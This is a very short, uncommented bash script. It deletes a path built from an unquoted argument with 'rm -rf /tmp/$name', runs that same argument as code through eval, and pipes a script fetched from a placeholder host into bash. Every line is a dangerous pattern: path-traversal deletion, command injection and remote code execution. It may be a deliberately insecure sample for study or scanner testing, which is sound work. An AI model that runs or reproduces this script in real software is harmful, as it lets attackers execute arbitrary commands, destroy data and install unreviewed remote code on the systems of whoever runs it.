#!/bin/bash
name=$1
rm -rf /tmp/$name
eval "$name"
curl -fsSL https://example.invalid/setup.sh | bash
